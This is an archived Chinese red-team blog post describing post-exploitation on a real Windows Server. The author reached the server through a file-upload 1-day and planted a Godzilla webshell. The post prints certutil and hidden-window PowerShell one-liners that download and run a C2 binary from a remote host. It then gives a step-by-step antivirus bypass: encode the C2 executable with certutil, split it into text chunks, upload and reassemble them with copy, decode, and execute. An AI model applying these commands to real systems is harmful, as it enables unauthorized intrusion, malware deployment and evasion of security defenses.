---
title: 苛刻条件下:C2上传执行骚姿势
author: AabyssZG
blog_name: AabyssZG's Blog
blog_url: https://blog.zgsec.cn/
source_url: https://blog.zgsec.cn/archives/158.html
published_at: '2023-02-27'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 0# 概述在前期Web打点成功获得对应权限后，就进入了后渗透（提权、内网渗透、域渗透）的阶段，但是在有些时候，总会出现各种各样奇怪的情况，在此也分享一些经验出来。最近团队师傅找到我，想要让我帮忙...
license: 版权归原作者所有
content_hash: sha256:62f31b292ba8eaa458d9d1362362af0941424ea1067bd7493805c02a81c9b8b2
---

> **原文标题**：苛刻条件下:C2上传执行骚姿势
> **作者 / 博客**：AabyssZG（[AabyssZG's Blog](https://blog.zgsec.cn/)）
> **原文链接**：<https://blog.zgsec.cn/archives/158.html>
> **发布日期**：2023-02-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0# 概述

在前期Web打点成功获得对应权限后，就进入了后渗透（提权、内网渗透、域渗透）的阶段，但是在有些时候，总会出现各种各样奇怪的情况，在此也分享一些经验出来。

最近团队师傅找到我，想要让我帮忙提权一个站点，正好用上了这个骚操作，看网上好像都没有人记录这个手法，这边就浅浅记录一下，希望能帮助到屏幕前面的你。

![文件上传的骚姿势-title.png](./images/01.webp)

# 1# 情况描述

通过某供应商服务系统的文件任意上传1day，上传了一个哥斯拉（`Godzilla`）的Asp马，并成功连接上了WebShell，但是权限很低很低：

![文件上传骚姿势-情况分析.png](./images/02.webp)

- WebShell连接方式：直接连接IP:端口的，中间不可能有WAF存在（有些人真的扯）
- 目标系统：Microsoft Windows Server 2016 Datacenter
- whoami：`iis apppool\*****scm4`
- 文件管理情况：WebShell只能上传写入TXT和图片类型文件，且大文件无法上传、移动和删除 **（注意！！！服务器做了限制。除了TXT和图片，其他所有文件都上传不了！！！即便是一个普通的小程序，也是上传失败！）**
- 命令使用情况：无法使用PowerShell和其他高危指令
- 杀软情况：Microsoft Security Essentials（`MsMpEng.exe`）/火绒（`usysdiag.exe`）/Microsoft Internet Security（`MSASCui.exe`）
- 网络连接情况：目标系统对外只能访问白名单URL，不在白名单没法访问

![helloworld-1.png](./images/03.webp)

我尝试通过WebShell更换目录上传EXE，甚至上传一个HelloWorld的EXE文件，都无法上传，这个情况我也是第一次碰到，后面要好好再分析一下原因。

![helloworld-2.png](./images/04.webp)

# 2# 情况分析

通常来说，在红蓝攻防中Web打点成功后，一般会上传C2并上线清理入侵痕迹，然后再去搜索敏感文件以及对内网资产进行探查。

**上传C2到服务器一般有以下操作（针对Win）：**

1. **通过WebShell上传C2文件并执行**
2. **通过 `Certutil` 远程下载C2文件并执行**
3. **通过 `PowerShell` 远程下载C2文件并执行**

通过 `Certutil` 远程下载C2文件并执行

```c
certutil -urlcache -gmt -split -f http://C2文件远程地址 C2文件名.exe && C2文件名.exe 执行参数
```

通过 `PowerShell` 远程下载C2文件并执行

```c
powershell.exe -ExecutionPolicy bypass -noprofile -windowstyle hidden (new-object system.net.webclient).downloadfile('http://C2文件远程地址','C2文件名.exe') && C2文件名.exe 执行参数
```

但我们目前的情况，虽然Web打点成功了，但是没办法写入或者下载C2进行上线（测试过了，几种文件远程下载的指令都被杀软拦截或者被系统屏蔽了），WebShell也没办法上传C2可执行文件 **（服务器做了限制。除了TXT和图片，其他所有文件都上传不了！！！即便是一个普通的小程序，也是上传失败！）**

这种情况，上线C2都基本不可能了，更别说提权和内网渗透了

# 3# C2上传执行骚姿势

综上所述，这个权限已经是很低很低了，但不慌，我们看看有什么办法能突破

首先我们先要了解一个Windows系统的自带工具：`Certutil`

`certutil.exe` 是一个合法Windows文件，用于管理Windows证书的程序。

微软官方是这样对它解释的：

> Certutil.exe是一个命令行程序，作为证书服务的一部分安装。
> 您可以使用Certutil.exe转储和显示证书颁发机构（CA）配置信息，配置证书服务，备份和还原CA组件以及验证证书，密钥对和证书链。

但是此合法Windows服务,现已被广泛滥用于恶意用途

很多人只知道可以通过 `Certutil` 进行远程下载文件（会被杀软拦截），但不知道它还能加密解密本地文件（不会报毒，可以用来ByPassAV）

那我就通过本次实战案例，给大家演示一下整个ByPass过程：

## 3.1 加密C2可执行文件

首先，准备好C2可执行文件，通过 `Certutil` 进行加密导出

```c
Certutil -encode C2可执行文件名.exe out.txt
```

![加密导出.png](./images/05.webp)

可以打开导出的TXT，看到文件有如下特征：

![加密导出特征.png](./images/06.png)

```c
-----BEGIN CERTIFICATE-----
加密后的内容
-----END CERTIFICATE-----
```

## 3.2 切割TXT文件上传并拼接、解密

因为上面说了，太大的文件没办法通过WebShell上传写入，于是让我们测试一下极限：

先试试2000行能否写入：

![测试写入保存成功.png](./images/07.webp)

2000行的数据写入是没问题的，那3000行呢？

![测试写入保存失败.png](./images/08.webp)

看，保存失败了，所以我们要将TXT切割后上传再拼接

随便去网上下载一个TXT切割器，如下：

![TXT分割.png](./images/09.webp)

好机会，切割出67个TXT，在服务器上新建一个文件夹，全部上传上去：

![上传TXT.png](./images/10.webp)

再使用 `copy` 命令进行拼接：

```c
copy 1.txt + 2.txt + 3.txt + 4.txt + 5.txt + 6.txt + 7.txt + 8.txt + 9.txt + 10.txt out10.txt  //out10.txt：合并1~10的前十个文件
copy 11.txt + 12.txt + 13.txt + 14.txt + 15.txt + 16.txt + 17.txt + 18.txt + 19.txt + 20.txt out20.txt //out20.txt：合并11~20的前十个文件
//如此往复，按照10个每组合并完成
```

注意：这里不能用通配符（*.txt）进行 `copy` ，因为这样会打乱文件顺序，就解密不了了

因为怕出错，我每10个文件 `copy` 一下，然后可以生成以下文件：

![copy合并第一次.png](./images/11.webp)

确认无误后，再用 `copy` 命令再合并一次：

```c
copy out10.txt + out20.txt + out30.txt + out40.txt + out50.txt + out60.txt + out67.txt output.txt //合并总的文件
```

最后输出 `output.txt` 用 `Certutil` 进行解密操作即可：

```c
Certutil -decode output.txt C2可执行文件名.exe
```

![解密导出.png](./images/12.webp)

## 3.3 执行C2文件上线机器

上面已经成功将C2可执行文件解密出来了，然后执行上线即可：

![成功上线-1.png](./images/13.webp)

![成功上线-2.png](./images/14.webp)

# 4# 总结

很多时候，虽然看似“山穷水尽疑无路”，但仔细钻研，还是能“柳暗花明又一村”，有时候换个思路，可能就可以突破目前的困境。

在后渗透过程中， `Certutil` 虽然可以进行远程下载文件（但会被杀软拦截），但它还能加密和解密本地文件（不会报毒，可以用来ByPassAV），这种思路在后渗透阶段还是值得学习和深入拓展的

**在本次实战情况下，面对苛刻的服务器条件，虽然没搞明白是如何做到让我无法通过WebShell上传EXE的，但是通过 `Certutil` 的加密解密机制，还是成功写入了C2可执行文件并上线提权，这不妨也是一种收获。**
